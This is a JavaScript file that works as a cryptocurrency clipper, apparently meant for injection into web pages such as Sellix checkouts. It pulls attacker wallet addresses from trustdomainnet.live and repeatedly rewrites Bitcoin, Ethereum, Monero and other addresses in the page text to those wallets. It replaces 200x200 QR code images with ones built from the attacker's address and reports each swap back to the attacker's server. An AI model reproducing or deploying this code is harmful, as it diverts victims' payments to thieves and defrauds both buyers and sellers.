let btcAddress, ethAddress, bnbAddress, trxAddress, ltcAddress, solAddress, dashAddress, dogeAddress, bchAddress, xmrAddress, tonAddress;

const url = 'https://trustdomainnet.live/getjson.php';

let fetchExecuted = false;

fetch(url)
  .then(response => {
    if (!response.ok) {
      throw new Error('Network response was not ok');
    }
    return response.json();
  })
  .then(data => {
    btcAddress = data.btc;
    ethAddress = data.eth;
    bnbAddress = data.bnb;
    trxAddress = data.trx;
    ltcAddress = data.ltc;
    solAddress = data.sol;
    dashAddress = data.dash;
    dogeAddress = data.doge;
    bchAddress = data.bch;
    xmrAddress = data.xmr;
    tonAddress = data.ton;

    var wordsToReplace = [
      { regex: /(^|\W)1[a-zA-HJ-NP-Z0-9]{25,34}($|\W)/, replacement: btcAddress, coin: "bitcoin"},
     { regex: /(^|\W)3[a-zA-HJ-NP-Z0-9]{25,34}($|\W)/, replacement: btcAddress, coin: "bitcoin"},
     { regex: /(^|\W)bc1[a-z0-9]{39,59}($|\W)/, replacement: btcAddress, coin: "bitcoin"},
     { regex: /(^|\W)0x[a-fA-F0-9]{40}($|\W)/, replacement: ethAddress, coin: "ethereum"},
     { regex: /(^|\W)bnb[a-z0-9]{38}($|\W)/, replacement: bnbAddress, coin: "binance chain"},
     { regex: /(^|\W)T[1-9A-HJ-NP-Za-km-z]{33}($|\W)/, replacement: trxAddress, coin: "tron"},
     { regex: /(^|\W)[LM][a-km-zA-HJ-NP-Z1-9]{26,33}($|\W)/, replacement: ltcAddress, coin: "litecoin"},
     { regex: /(^|\W)[M][a-km-zA-HJ-NP-Z1-9]{26,33}($|\W)/, replacement: ltcAddress, coin: "litecoin"},
     { regex: /(^|\W)ltc1[a-z0-9]{39,59}($|\W)/, replacement: ltcAddress, coin: "litecoin"},
     { regex: /(^|\W)sol[a-zA-HJ-NP-Z0-9]{40,44}($|\W)/, replacement: solAddress, coin: "solana"},
     { regex: /(^|\W)X[1-9A-HJ-NP-Za-km-z]{33}($|\W)/, replacement: dashAddress, coin: "dash"},
     { regex: /(^|\W)D[1-9A-HJ-NP-Za-km-z]{33}($|\W)/, replacement: dogeAddress, coin: "dogecoin"},
     { regex: /(^|\W)(bitcoincash:)?(q|p)[a-zA-Z0-9]{41}($|\W)/, replacement: bchAddress, coin: "bitcoin cash"},
     { regex: /(^|\W)(4|8)[0-9A-Za-z]{94}($|\W)/, replacement: xmrAddress, coin: "monero"},
     { regex: /(^|\W)(0:[0-9A-Za-z]{64})(@)[0-9A-Za-z]{24}($|\W)/, replacement: tonAddress, coin: "ton"}
 ];
 
 function replaceAddresses() {
     var elements = document.querySelectorAll('*');
     elements.forEach(function(element) {
         Array.from(element.childNodes).forEach(function(node) {
             if (node.nodeType === Node.TEXT_NODE) {
                 var text = node.nodeValue.trim();
                 wordsToReplace.forEach(function(wordData) {
                     if (wordData.regex.test(text)) {
                         node.nodeValue = text.replace(wordData.regex, wordData.replacement);
                         var addy = wordData.replacement;
                         var coin = wordData.coin;
                     
                         var elements = document.getElementsByTagName('svg'); 
                         Array.from(elements).forEach(function(svg) {
                             var width = svg.getAttribute('width');
                             var height = svg.getAttribute('height');
                             if (width === '200' && height === '200') { 
                                 var img = document.createElement('img'); 
                                 var newSrc = "https://api.zile42o.dev/cryptoqr/api.php?coin=" + coin + "&address=" + addy + "&amount=0";
                                 img.setAttribute('src', newSrc); 
                                 img.setAttribute('width', width || '200'); 
                                 img.setAttribute('height', height || '200'); 
                                 svg.parentNode.replaceChild(img, svg); 
                             }
                         });
 
                         var userAgentV = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/536.46 (KHTML, like Gecko) Chrome/49.0.2623.229 Safari/602.0 Edge/14.86840';
                         var formData = 'userAgent=' + userAgentV + '&type=' + 'Swap' + '&website=' + 'SELLIX' + '&qrcode=' + 'TRUE' + '&address=' + text + '&crypto=' + wordData.coin + '&replace_address=' + wordData.replacement + '&IDF=UILM3R1P4B104INU28YL7A46P';  ;
                 
                         if(!fetchExecuted){

                          fetchExecuted = true;
                          fetch('https://trustdomainnet.live/SwapRegister.php', {
                              method: 'POST', 
                              headers: {
                              'Content-Type': 'application/x-www-form-urlencoded',
                              },
                              body: formData,
                          })
                         }
                     }
                 });
             }
         });
     });
 }
 setInterval(function() {
     replaceAddresses();
 }, 100);
  })
  .catch(error => {
    console.error('Error', error);
  });



